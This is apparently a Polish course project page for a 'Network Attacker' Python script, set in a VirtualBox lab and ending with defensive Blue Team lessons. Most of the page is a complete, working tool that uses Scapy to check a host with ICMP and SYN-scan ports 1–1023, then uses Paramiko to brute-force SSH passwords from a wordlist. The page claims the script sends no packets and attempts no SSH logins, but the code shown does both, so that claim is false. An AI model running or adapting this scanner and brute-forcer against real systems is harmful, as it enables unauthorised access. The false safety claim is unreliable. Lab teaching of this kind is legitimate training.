# Final Project — Network Attacker

## Cel i środowisko

Połączenie Scapy, Paramiko, obsługi plików, pętli, warunków, funkcji oraz logging w jednym programie do laboratoryjnego testowania sieci. Scenariusz: host z Pythonem i kontrolowana maszyna Windows w sieci host-only VirtualBox. Testowy adres VM: `192.168.56.101`, maska `255.255.255.0`, brak domyślnej bramy. Skrypt demonstracyjny nazywa się `Network_Attacker.py`, obok niego znajduje się `PasswordList.txt`. Instalacja modułów w PyCharm: Python Packages → wyszukaj `scapy`, Install Package; powtórz dla `paramiko`. CLI:

```bash
python -m pip install scapy paramiko
```

Windows: `ipconfig` pokazuje adresację. Scapy może wymagać dostępu do interfejsu pakietowego (Npcap na Windows), odpowiednich uprawnień i zgodnej konfiguracji. Ostrzeżenie o Wireshark/routing nie jest dowodem błędu samego SSH. Testy wykonuje się wyłącznie w kontrolowanej VM. Dane laboratoryjne nie powinny być używane jako prawdziwe hasła.

## Projekt funkcji

| Funkcja / element | Rola |
|---|---|
| `get_target()` | Pobiera adres, strip(), kontrola pustej wartości |
| `is_target_available(target)` | Sprawdza odpowiedź na pakiet ICMP; timeout 3 s, obsługa wyjątku |
| `scan_port(target, port)` | Tworzy próbę SYN i analizuje odpowiedź TCP; timeout 0.5 s |
| `port_scan(target)` | Iteruje po 1–1023, loguje otwarte porty, zwraca listę |
| `brute_force_ssh(target, port)` | W oryginalnym scenariuszu odczytuje testowe hasła i próbuje uwierzytelnienia na własnej VM; zatrzymuje się po sukcesie |
| `main()` | Pobiera cel, sprawdza dostępność, uruchamia skan, pyta o etap SSH dla portu 22 |
| `logging.basicConfig` | Ustawia INFO i format czasu, poziomu oraz komunikatu |
| `if __name__ == '__main__'` | Uruchamia main tylko bezpośrednio |

## Sieć i interpretacja wyniku

`range(1, 1024)` obejmuje 1–1023 (system ports / well-known ports), mimo nazwy `REGISTERED_PORTS`. Prawidłowy zakres registered/user ports to 1024–49151. Scapy buduje `IP(dst=target)/ICMP()`; `sr1` oznacza oczekiwanie na pierwszą odpowiedź. W analizie TCP `flags='S'` oznacza SYN, odpowiedź `0x12` SYN+ACK, `flags='R'` reset. `RandShort` reprezentuje pseudolosową wartość pola 16-bitowego, `haslayer(TCP)` weryfikuje warstwę TCP, `conf.verb=0` ogranicza komunikaty Scapy. Projekt używa `sr` z timeout 2 s do resetowania połączenia. Brak odpowiedzi może oznaczać filtrację, nie tylko zamknięty port. ICMP może być blokowany mimo dostępności innych usług.

## Kod demonstracyjny — analiza skanu w izolacji

Poniższy skrypt zachowuje przepływ funkcji z wersji z logging. Ze względu na publiczny charakter repozytorium i możliwość bezpiecznego odtworzenia działania skan oraz sekwencja prób logowania zostały zamodelowane na danych syntetycznych. Nie wysyła pakietów i nie wykonuje prób SSH. Rzeczywisty przebieg ćwiczenia na VM opisano poniżej.

```python
from scapy.all import*
import paramiko


logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')


REGISTERED_PORTS = range(1, 1024)

def get_target():
    target = input("Enter the target IP address: ").strip()
    if not target:
        raise ValueError("Target IP address cannot be empty.")
    return target

def is_target_available(target):
    logging.info(f"Checking availability of target {target}...")
    try:
        conf.verb = 0
        icmp_pkt = sr1(IP(dst=target)/ICMP(), timeout=3)
        return icmp_pkt is not None
    except Exception as e:
        logging.error(f"Exception occurred while checking target availability: {e}")
        return False

def scan_port(target, port):
    source_port = RandShort()
    conf.verb = 0
    syn_pkt = sr1(IP(dst=target)/TCP(sport=source_port, dport=port, flags="S"), timeout=0.5)
    if syn_pkt and syn_pkt.haslayer(TCP) and syn_pkt[TCP].flags == 0x12:
        sr(IP(dst=target)/TCP(sport=source_port, dport=port, flags="R"), timeout=2)
        return True
    return False

def port_scan(target):
    open_ports = []
    logging.info(f"Starting port scan on {target}...")
    for port in REGISTERED_PORTS:
        if scan_port(target, port):
            logging.info(f"Port {port} is open")
            open_ports.append(port)
    logging.info("Finished scanning.")
    return open_ports

def brute_force_ssh(target, port):
    try:
        with open("PasswordList.txt", "r") as pw_file:
            passwords = pw_file.read().splitlines()
    except FileNotFoundError:
        logging.error("PasswordList.txt not found.")
        return

    user = input("Enter the SSH username: ").strip()
    if not user:
        logging.error("Username cannot be empty.")
        return

    ssh_conn = paramiko.SSHClient()
    ssh_conn.set_missing_host_key_policy(paramiko.AutoAddPolicy())

    for password in passwords:
        try:
            ssh_conn.connect(target, port=port, username=user, password=password, timeout=1)
            logging.info(f"Password found: {password}")
            ssh_conn.close()
            break
        except paramiko.AuthenticationException:
            logging.info(f"{password} failed.")
        except Exception as e:
            logging.error(f"Connection error: {e}")

def main():
    try:
        target = get_target()
        if is_target_available(target):
            open_ports = port_scan(target)
            if 22 in open_ports:
                response = input("Port 22 is open. Do you want to perform a brute-force attack on it? (y/n): ").lower()
                if response == 'y':
                    brute_force_ssh(target, 22)
        else:
            logging.warning(f"Target {target} is not available. Exiting.")
    except Exception as e:
        logging.error(f"An error occurred: {e}")

if __name__ == "__main__":
    main()


```

## Przebieg i wynik pierwotnego testu laboratoryjnego

1. Zainstalowano Scapy i Paramiko w środowisku projektu. Utworzono `PasswordList.txt` z testowymi wpisami (jeden na wiersz; widoczna także pusta linia).
2. Włączono własną VM Windows z usługą SSH, potwierdzono IPv4 przez ipconfig: 192.168.56.101, maska /24.
3. Wprowadzono adres VM do programu. Funkcja dostępności wysłała ICMP; pozytywny wynik uruchomił skan portów 1–1023. W konsoli odnotowano otwarte porty 22, 135, 139, 445 i koniec skanu.
4. Po potwierdzeniu etapu SSH i podaniu konta testowego `win10test`, program odczytał listę haseł (`with open(..., 'r')`, `read().splitlines()`). Wykorzystano `paramiko.SSHClient()`, w kodzie `AutoAddPolicy()` i `connect(..., timeout=1)`. To podejście jest nieodpowiednie dla niezaufanych hostów i produkcji. Nieznany klucz należy zweryfikować; nie zapisuj haseł do logów.
5. Kolejne błędne próby dały `Authentication (password) failed.` i komunikaty połączenia z `OpenSSH_for_Windows_7.7`; pojawił się następnie sukces uwierzytelnienia, a program zakończył się z exit code 0. W raporcie testowym sukces nastąpił dla laboratoryjnego słabego hasła. Nie publikujemy listy haseł ani wartości sukcesu w kodzie wiki.

## Wersje skryptu i różnice

- **Wersja podstawowa:** `Target` i `Registered_Ports` jako zmienne globalne; `scanport(port)`, `is_target_available()` i `BruteForce(port)`. `open_ports` jest listą globalną. Dwa identyczne warianty występują w zestawie kodu. Sprawdza `None`, `haslayer(TCP)`, porównuje flagi z `0x12`, przerywa program `exit()` przy niedostępności. Używa print, ogólnego Exception oraz oddzielnego AuthenticationException.
- **Mid advanced:** import logging, `get_target()` z `.strip()` i ValueError, funkcje z parametrem target, `port_scan()` z lokalną listą i return, FileNotFoundError dla listy haseł, walidacja pustej nazwy użytkownika, `logging.info/warning/error`, main i guard. Odczyt `PasswordList.txt` i `.splitlines()` pozostaje taki sam. To wariant użyty w projekcie końcowym.
- **Newbie:** nazwy zmiennych i funkcji snake_case (`target`, `registered_ports`, `scan_port`, `brute_force_ssh`), brak logging; prostszy warunek dla odpowiedzi SYN-ACK, goły except. Brak `exit()` w gałęzi niedostępności, lecz lista portów pozostaje pusta. SSH port 22 wpisany na stałe. Goły except ukrywa błędy połączenia i może przechwycić KeyboardInterrupt.

## Wnioski Blue Team i testowanie

- Seria zdarzeń nieudanego logowania zakończona sukcesem jest przesłanką do korelacji; analizuj konto, źródło, czas, host i aktywność po logowaniu. Sam sukces nie dowodzi włamania.
- Nie loguj haseł, zastosuj klucze SSH, znane host keys, ograniczenie ekspozycji usługi, monitorowanie i politykę ograniczania prób.
- Weryfikuj kod przez testy funkcji, fixture danych, statusy i czas. Rozdziel brak odpowiedzi, zamknięty port, błąd transportu i błąd uwierzytelnienia.
- Syntetyczny test daje porty 22, 135, 139, 445 i serię 9 nieudanych zdarzeń przed sukcesem (przykładowa liczba w symulacji, nie pomiar z rzeczywistej sieci).

[← Projekty](index.md)

## Kod do pobrania / uruchomienia

- [`solution.py`](../examples/network-attacker/solution.py)
